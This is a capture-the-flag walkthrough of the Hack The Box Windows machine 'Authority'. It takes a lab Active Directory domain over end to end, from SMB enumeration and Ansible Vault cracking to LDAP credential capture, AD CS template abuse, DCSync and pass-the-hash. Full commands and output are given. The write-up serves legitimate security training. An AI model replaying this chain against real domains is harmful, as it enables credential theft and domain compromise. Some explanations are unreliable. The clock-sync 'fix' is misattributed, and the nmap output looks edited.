# AUTHORITY

[Machine link](https://app.hackthebox.com/machines/Authority)

![Machine Badge](https://img.shields.io/badge/Machine-Authority-yellow)
![OS](https://img.shields.io/badge/OS-Windows-blue)
![Difficulty](https://img.shields.io/badge/Difficulty-Medium-yellow)

| Property         | Value                                                                                                                                     |
| ---------------- | ----------------------------------------------------------------------------------------------------------------------------------------- |
| **OS**           | Windows                                                                                                                                   |
| **Difficulty**   | Medium                                                                                                                                    |
| **Release Date** | 2023-07-15                                                                                                                                |
| **Retire Date**  | 2023-12-09                                                                                                                                |
| **IP**           | `10.129.9.105`                                                                                                                            |
| **Techniques**   | Ansible Vault cracking (`ansible2john`, `hashcat`), PWM LDAP coercion, WinRM (`evil-winrm`), AD CS `CorpVPN` abuse, DCSync, Pass-the-Hash |
| **Tags**         | `#windows` `#activedirectory` `#smb` `#ansible` `#hashcat` `#pwm` `#ldap` `#winrm` `#adcs` `#dcsync` `#pth`                               |

---

## Summary

**Authority** is a Medium difficulty Windows Active Directory machine. An unauthenticated `Development` SMB share leaks Ansible Vault hashes from a PWM deployment; cracking the shared vault password with hashcat decrypts the PWM admin credentials. Using PWM's 'Test LDAP Profile' feature to point LDAP at our listener reveals `svc_ldap`'s plaintext password, giving WinRM access. Because `Domain Computers` can enroll in the vulnerable `CorpVPN` AD CS template, we add a machine account, request a certificate impersonating `administrator`, fix the Kerberos error by syncing clocks, grant `svc_ldap` control of the domain DACL, and DCSync the Administrator's NTLM hash for a pass-the-hash WinRM session.

---

## Enumeration

### Nmap Scan

```console
❯ nmap -sC -sV 10.129.9.105
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-30 21:34 +0100
Nmap scan report for 10.129.9.105
Host is up (0.29s latency).
Not shown: 986 closed tcp ports (reset)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft IIS httpd 10.0
|_http-title: IIS Windows Server
| http-methods:
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-30 16:38:41Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: authority.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-30T16:39:41+00:00; -3h59m59s from scanner time.
| ssl-cert: Subject:
| Subject Alternative Name: othername: UPN:AUTHORITY$@htb.corp, DNS:authority.htb.corp, DNS:htb.corp, DNS:HTB
| Not valid before: 2022-08-09T23:03:21
|_Not valid after:  2024-08-09T23:13:21
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: authority.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject:
| Subject Alternative Name: othername: UPN:AUTHORITY$@htb.corp, DNS:authority.htb.corp, DNS:htb.corp, DNS:HTB
| Not valid before: 2022-08-09T23:03:21
|_Not valid after:  2024-08-09T23:13:21
|_ssl-date: 2026-12-30T16:39:40+00:00; -3h59m59s from scanner time.
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: authority.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-30T16:39:41+00:00; -3h59m59s from scanner time.
| ssl-cert: Subject:
| Subject Alternative Name: othername: UPN:AUTHORITY$@htb.corp, DNS:authority.htb.corp, DNS:htb.corp, DNS:HTB
| Not valid before: 2022-08-09T23:03:21
|_Not valid after:  2024-08-09T23:13:21
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: authority.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-30T16:39:40+00:00; -3h59m59s from scanner time.
| ssl-cert: Subject:
| Subject Alternative Name: othername: UPN:AUTHORITY$@htb.corp, DNS:authority.htb.corp, DNS:htb.corp, DNS:HTB
| Not valid before: 2022-08-09T23:03:21
|_Not valid after:  2024-08-09T23:13:21
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
| tls-alpn:
|_  h2
|_http-title: Site doesn't have a title (text/html;charset=ISO-8859-1).
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=172.16.2.118
| Not valid before: 2026-12-28T16:26:46
|_Not valid after:  2028-12-30T04:05:10
Service Info: Host: AUTHORITY; OS: Windows; CPE: cpe:/o:microsoft:windows
```

```console
echo "10.129.9.105 authority.htb authority.htb.corp" | sudo tee -a /etc/hosts
```

### Task 1

**What is the name of the web-based service running on TCP 8443?**

**ans:** `PWM`

### Task 2

**What is the name of the SMB share that allows READ access to unauthenticated users?**

```console
❯ crackmapexec smb authority.htb -u 'hello' -p '' --shares
SMB         authority.htb   445    AUTHORITY        [*] Windows 10 / Server 2019 Build 17763 x64 (name:AUTHORITY) (domain:authority.htb) (signing:True) (SMBv1:False)
SMB         authority.htb   445    AUTHORITY        [+] authority.htb\hello:
SMB         authority.htb   445    AUTHORITY        [+] Enumerated shares
SMB         authority.htb   445    AUTHORITY        Share           Permissions     Remark
SMB         authority.htb   445    AUTHORITY        -----           -----------     ------
SMB         authority.htb   445    AUTHORITY        ADMIN$                          Remote Admin
SMB         authority.htb   445    AUTHORITY        C$                              Default share
SMB         authority.htb   445    AUTHORITY        Department Shares
SMB         authority.htb   445    AUTHORITY        Development     READ
SMB         authority.htb   445    AUTHORITY        IPC$            READ            Remote IPC
SMB         authority.htb   445    AUTHORITY        NETLOGON                        Logon server share
SMB         authority.htb   445    AUTHORITY        SYSVOL                          Logon server share
```

**ans:** `Development`

### Task 3

**What is the value of the pwn_admin_password?**

I log in to the `Development` share and download all files locally for easier enumeration:

```console
❯ smbclient \\\\authority.htb\\Development
Password for [WORKGROUP\dreamer]:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Fri Mar 17 14:20:38 2023
  ..                                  D        0  Fri Mar 17 14:20:38 2023
  Automation                          D        0  Fri Mar 17 14:20:40 2023

                5888511 blocks of size 4096. 1493811 blocks available
smb: \> recursive on
recursive: command not found
smb: \> recurse ON
smb: \> prompt OFF
smb: \> mget *
getting file \Automation\Ansible\ADCS\.ansible-lint of size 259 as Automation/Ansible/ADCS/.ansible-lint (0.5 KiloBytes/sec) (average 0.5 KiloBytes/sec)
[output truncated]
getting file \Automation\Ansible\ADCS\molecule\default\prepare.yml of size 371 as Automation/Ansible/ADCS/molecule/default/prepare.yml (0.7 KiloBytes/sec) (average 2.4 KiloBytes/sec)
smb: \>
```

```console
❯ ls
authority.md  Automation
❯ tree Automation
Automation
└── Ansible
    ├── ADCS
    │   ├── defaults
    │   │   └── main.yml
    │   ├── LICENSE
    │   ├── meta
    │   │   ├── main.yml
    │   │   └── preferences.yml
    │   ├── molecule
    │   │   └── default
    │   │       ├── converge.yml
    │   │       ├── molecule.yml
    │   │       └── prepare.yml
    │   ├── README.md
    │   ├── requirements.txt
    │   ├── requirements.yml
    │   ├── SECURITY.md
    │   ├── tasks
    │   │   ├── assert.yml
    │   │   ├── generate_ca_certs.yml
    │   │   ├── init_ca.yml
    │   │   ├── main.yml
    │   │   └── requests.yml
    │   ├── templates
    │   │   ├── extensions.cnf.j2
    │   │   └── openssl.cnf.j2
    │   ├── tox.ini
    │   └── vars
    │       └── main.yml
    ├── LDAP
    │   ├── defaults
    │   │   └── main.yml
    │   ├── files
    │   │   └── pam_mkhomedir
    │   ├── handlers
    │   │   └── main.yml
    │   ├── meta
    │   │   └── main.yml
    │   ├── README.md
    │   ├── tasks
    │   │   └── main.yml
    │   ├── templates
    │   │   ├── ldap_sudo_groups.j2
    │   │   ├── ldap_sudo_users.j2
    │   │   ├── sssd.conf.j2
    │   │   └── sudo_group.j2
    │   ├── TODO.md
    │   ├── Vagrantfile
    │   └── vars
    │       ├── debian.yml
    │       ├── main.yml
    │       ├── redhat.yml
    │       └── ubuntu-14.04.yml
    ├── PWM
    │   ├── ansible.cfg
    │   ├── ansible_inventory
    │   ├── defaults
    │   │   └── main.yml
    │   ├── handlers
    │   │   └── main.yml
    │   ├── meta
    │   │   └── main.yml
    │   ├── README.md
    │   ├── tasks
    │   │   └── main.yml
    │   └── templates
    │       ├── context.xml.j2
    │       └── tomcat-users.xml.j2
    └── SHARE
        └── tasks
            └── main.yml

26 directories, 46 files
```

Under `PWM/defaults/main.yml` we find Ansible Vault hashes for `pwm_admin_login`, `pwm_admin_password` and `ldap_admin_password`. We strip leading whitespace with `sed` before converting with `ansible2john.py`:

```console
❯ sed -i 's/^[ \t]*//' hashes
❯ cat hashes
---
pwm_run_dir: "{{ lookup('env', 'PWD') }}"

pwm_hostname: authority.htb.corp
pwm_http_port: "{{ http_port }}"
pwm_https_port: "{{ https_port }}"
pwm_https_enable: true

pwm_require_ssl: false

pwm_admin_login: !vault |
$ANSIBLE_VAULT;1.1;AES256
32666534386435366537653136663731633138616264323230383566333966346662313161326239
6134353663663462373265633832356663356239383039640a346431373431666433343434366139
35653634376333666234613466396534343030656165396464323564373334616262613439343033
6334326263326364380a653034313733326639323433626130343834663538326439636232306531
3438

pwm_admin_password: !vault |
$ANSIBLE_VAULT;1.1;AES256
31356338343963323063373435363261323563393235633365356134616261666433393263373736
3335616263326464633832376261306131303337653964350a363663623132353136346631396662
38656432323830393339336231373637303535613636646561653637386634613862316638353530
3930356637306461350a316466663037303037653761323565343338653934646533663365363035
6531

ldap_uri: ldap://127.0.0.1/
ldap_base_dn: "DC=authority,DC=htb"
ldap_admin_password: !vault |
$ANSIBLE_VAULT;1.1;AES256
63303831303534303266356462373731393561313363313038376166336536666232626461653630
3437333035366235613437373733316635313530326639330a643034623530623439616136363563
34646237336164356438383034623462323531316333623135383134656263663266653938333334
3238343230333633350a646664396565633037333431626163306531336336326665316430613566
3764
```

Now I split each vault into a separate file and convert them with `ansible2john.py`:

```console
❯ nvim vault1
❯ nvim vault2
❯ nvim vault3

❯ ansible2john vault1 vault2 vault3 > vault_hashes
❯ cat vault_hashes
vault1:$ansible$0*0*2fe48d56e7e16f71c18abd22085f39f4fb11a2b9a456cf4b72ec825fc5b9809d*e041732f9243ba0484f582d9cb20e148*4d1741fd34446a95e647c3fb4a4f9e4400eae9dd25d734abba49403c42bc2cd8
vault2:$ansible$0*0*15c849c20c74562a25c925c3e5a4abafd392c77635abc2ddc827ba0a1037e9d5*1dff07007e7a25e438e94de3f3e605e1*66cb125164f19fb8ed22809393b1767055a66deae678f4a8b1f8550905f70da5
vault3:$ansible$0*0*c08105402f5db77195a13c1087af3e6fb2bdae60473056b5a477731f51502f93*dfd9eec07341bac0e13c62fe1d0a5f7d*d04b50b49aa665c4db73ad5d8804b4b2511c3b15814ebcf2fe98334284203635
❯ hashcat -a 0 --username vault_hashes /usr/share/wordlists/rockyou.txt
hashcat (v7.1.2) starting in autodetect mode
Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

$ansible$0*0*15c849c20c74562a25c925c3e5a4abafd392c77635abc2ddc827ba0a1037e9d5*1dff07007e7a25e438e94de3f3e605e1*66cb125164f19fb8ed22809393b1767055a66deae678f4a8b1f8550905f70da5:!@#$%^&*
$ansible$0*0*2fe48d56e7e16f71c18abd22085f39f4fb11a2b9a456cf4b72ec825fc5b9809d*e041732f9243ba0484f582d9cb20e148*4d1741fd34446a95e647c3fb4a4f9e4400eae9dd25d734abba49403c42bc2cd8:!@#$%^&*
$ansible$0*0*c08105402f5db77195a13c1087af3e6fb2bdae60473056b5a477731f51502f93*dfd9eec07341bac0e13c62fe1d0a5f7d*d04b50b49aa665c4db73ad5d8804b4b2511c3b15814ebcf2fe98334284203635:!@#$%^&*
```

Now I can decrypt each vault with the cracked password; I set up `ansible-vault`:

```console
❯ python3 -m venv ansible-venv ; source ansible-venv/bin/activate
❯ pip install ansible-vault
Collecting ansible-vault
[output truncated]
```

**Password:** `!@#$%^&*`

```console
❯ cat vault1 | ansible-vault decrypt
/home/dreamer/writeups/HackTheBox/machine/authority/ansible-venv/lib/python3.14/site-packages/ansible/_internal/_ssh/_ssh_agent.py:17: CryptographyDeprecationWarning: DSA is deprecated and support will be removed in a future release. Use a more modern signature algorithm.
  from cryptography.hazmat.primitives.asymmetric.dsa import (
Vault password:
Decryption successful
svc_pwm
❯ cat vault2 | ansible-vault decrypt
/home/dreamer/writeups/HackTheBox/machine/authority/ansible-venv/lib/python3.14/site-packages/ansible/_internal/_ssh/_ssh_agent.py:17: CryptographyDeprecationWarning: DSA is deprecated and support will be removed in a future release. Use a more modern signature algorithm.
  from cryptography.hazmat.primitives.asymmetric.dsa import (
Vault password:
Decryption successful
pWm_@dm!N_!23
❯ cat vault3 | ansible-vault decrypt
/home/dreamer/writeups/HackTheBox/machine/authority/ansible-venv/lib/python3.14/site-packages/ansible/_internal/_ssh/_ssh_agent.py:17: CryptographyDeprecationWarning: DSA is deprecated and support will be removed in a future release. Use a more modern signature algorithm.
  from cryptography.hazmat.primitives.asymmetric.dsa import (
Vault password:
Decryption successful
DevT3st@123
```

**ans:** `pWm_@dm!N_!23`

### Task 4

**Inside the PWM configuration editor, on one of the pages there's a way to get Authority to try to authenticate to our server using LDAP. What is the text on the button (ignoring any emoji) that initiates that connection?**

**Login:** `svc_pwm`:`pWm_@dm!N_!23`

**ans:** `Test LDAP Profile`

### Task 5

**What is the svc_ldap user's password?**

Replace the LDAP URL (remove the `s` so `ldaps` becomes `ldap`) with your own IP and port while a Netcat listener is active:

```console
❯ nc -lvnp 389
listening on [any] 389 ...
connect to [10.10.15.70] from (UNKNOWN) [10.129.9.105] 62472
0Y`T;CN=svc_ldap,OU=Service Accounts,OU=CORP,DC=authority,DC=htb�lDaP_1n_th3_cle4r!
```

**ans:** `lDaP_1n_th3_cle4r!`

### Task 6 — User Flag

**Submit the flag located on the svc_ldap user's desktop.**

I log in through `evil-winrm` using the newly found credentials:

```console
❯ evil-winrm -i authority.htb -u svc_ldap -p lDaP_1n_th3_cle4r!

Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint

Info: Connection successful
*Evil-WinRM* PS C:\Users\svc_ldap\Documents> cd ..
*Evil-WinRM* PS C:\Users\svc_ldap> dir


    Directory: C:\Users\svc_ldap


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
d-r---        3/24/2023  11:27 PM                3D Objects
d-r---        3/24/2023  11:27 PM                Contacts
d-r---        6/28/2023   6:38 PM                Desktop
d-r---        3/24/2023  11:27 PM                Documents
d-r---        3/24/2023  11:27 PM                Downloads
d-r---        3/24/2023  11:27 PM                Favorites
d-r---        3/24/2023  11:27 PM                Links
d-r---        3/24/2023  11:27 PM                Music
d-r---        3/24/2023  11:27 PM                Pictures
d-r---        3/24/2023  11:27 PM                Saved Games
d-r---        3/24/2023  11:27 PM                Searches
d-r---        3/24/2023  11:27 PM                Videos


*Evil-WinRM* PS C:\Users\svc_ldap> cd Desktop
*Evil-WinRM* PS C:\Users\svc_ldap\Desktop> dir


    Directory: C:\Users\svc_ldap\Desktop


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---       12/30/2026  11:27 AM             34 user.txt


*Evil-WinRM* PS C:\Users\svc_ldap\Desktop> type user.txt
b61c07d22afea467e950b3a3686ca685
```

### Task 7

**What is the name of the vulnerable template in ADCS on Authority?**

I use `certipy` to enumerate AD CS, installed from `https://github.com/ly4k/Certipy/wiki/04-%E2%80%90-Installation`:

```console
❯ certipy find -u svc_ldap -p 'lDaP_1n_th3_cle4r!' -target authority.htb -text -stdout -vulnerable
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[!] DNS resolution failed: The DNS query name does not exist: authority.htb.
[!] Use -debug to print a stacktrace
[*] Finding certificate templates
[*] Found 37 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 13 enabled certificate templates
[*] Finding issuance policies
[*] Found 21 issuance policies
[*] Found 0 OIDs linked to templates
Certificate Templates
  0
    Template Name                       : CorpVPN
    Display Name                        : Corp VPN
    Certificate Authorities             : AUTHORITY-CA
```

**ans:** `CorpVPN`

### Task 8

**What group (in the format given in the certipy output) has dangerous access to the CorpVPN template?**

```console
    Permissions
      Enrollment Permissions
        Enrollment Rights               : AUTHORITY.HTB\Domain Computers
```

**ans:** `AUTHORITY.HTB\Domain Computers`

### Task 9

**When trying to authenticate as the administrator user using a .pfx file generated by certipy, what error comes back from the DC?**

Now I add a computer account with `addcomputer.py`:

```console
❯ addcomputer.py 'authority.htb/svc_ldap:lDaP_1n_th3_cle4r!' -method LDAPS -computer-name wed -computer-pass password -dc-ip 10.129.9.105
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Successfully added machine account wed$ with password password.
```

Then I request a certificate for `administrator@authority.htb` with `certipy req`:

```console
❯ certipy req -username 'wed$' -password 'password' -ca AUTHORITY-CA -dc-ip 10.129.9.105 -template CorpVPN -upn administrator@authority.htb -dns authority.htb -debug
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[+] Nameserver: '10.129.9.105'
[+] DC IP: '10.129.9.105'
[+] DC Host: None
[+] Target IP: '10.129.9.105'
[+] Remote Name: '10.129.9.105'
[+] Domain: ''
[+] Username: 'WED$'
[+] Generating RSA key
[*] Requesting certificate via RPC
[+] Trying to connect to endpoint: ncacn_np:10.129.9.105[\pipe\cert]
[+] Connected to endpoint: ncacn_np:10.129.9.105[\pipe\cert]
[*] Request ID is 2
[*] Successfully requested certificate
[*] Got certificate with multiple identities
    UPN: 'administrator@authority.htb'
    DNS Host Name: 'authority.htb'
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'administrator_authority.pfx'
[+] Attempting to write data to 'administrator_authority.pfx'
[+] Data written to 'administrator_authority.pfx'
[*] Wrote certificate and private key to 'administrator_authority.pfx'
```

```console
❯ certipy auth -pfx administrator_authority.pfx -dc-ip 10.129.9.105 -domain authority.htb
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator@authority.htb'
[*]     SAN DNS Host Name: 'authority.htb'
[*] Found multiple identities in certificate
[*] Please select an identity:
    [0] UPN: 'administrator@authority.htb' (administrator@authority.htb)
    [1] DNS Host Name: 'authority.htb' (authority$@htb)
> 0
[*] Using principal: 'administrator@authority.htb'
[*] Trying to get TGT...
[-] Got error while trying to request TGT: Kerberos SessionError: KDC_ERR_PADATA_TYPE_NOSUPP(KDC has no support for padata type)
[-] Use -debug to print a stacktrace
[-] See the wiki for more information
```

**ans:** `KDC_ERR_PADATA_TYPE_NOSUPP`

### Task 10

**What is the administrator user's NTLM hash?**

To fix the error, I sync the clocks:

```console
❯ sudo timedatectl set-ntp false
❯ certipy auth -pfx administrator_authority.pfx -dc-ip 10.129.9.105 -domain authority.htb
```

```console
❯ certipy auth -pfx administrator_authority.pfx -dc-ip 10.129.9.105 -domain authority.htb -ldap-shell

Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator@authority.htb'
[*]     SAN DNS Host Name: 'authority.htb'
[*] Connecting to 'ldaps://10.129.9.105:636'
[*] Authenticated to '10.129.9.105' as: 'u:HTB\\Administrator'
Type help for list of commands

# grant_control (objectClass=domain) svc_ldap
Resolved 'svc_ldap' to 'S-1-5-21-622327497-3269355298-2248959698-1601'
Resolved '(objectClass=domain)' to 'DC=authority,DC=htb'
DACL modified successfully!
'svc_ldap' now has control of 'DC=authority,DC=htb'

# exit
Bye!
❯ impacket-secretsdump 'authority.htb/svc_ldap:lDaP_1n_th3_cle4r!@10.129.9.105' -just-dc-user administrator
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:6961f422924da90a6928197429eea4ed:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:72c97be1f2c57ba5a51af2ef187969af4cf23b61b6dc444f93dd9cd1d5502a81
Administrator:aes128-cts-hmac-sha1-96:b5fb2fa35f3291a1477ca5728325029f
Administrator:des-cbc-md5:8ad3d50efed66b16
[*] Cleaning up...
```

### Root Flag

```console
❯ evil-winrm -i authority.htb -u Administrator -p 6961f422924da90a6928197429eea4ed

Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint

Error: Cannot establish connection to remote endpoint. Check credentials and network.

Error: WinRM::WinRMAuthorizationError: WinRM::WinRMAuthorizationError
❯ evil-winrm -i authority.htb -u Administrator -H 6961f422924da90a6928197429eea4ed

Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint

Info: Connection successful
*Evil-WinRM* PS C:\Users\Administrator\Documents> cd ..
*Evil-WinRM* PS C:\Users\Administrator> cd Desktop
*Evil-WinRM* PS C:\Users\Administrator\Desktop> dir


    Directory: C:\Users\Administrator\Desktop


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---       12/30/2026  11:27 AM             34 root.txt


*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
541d69991130c6b10ba7261c36ae0043
```
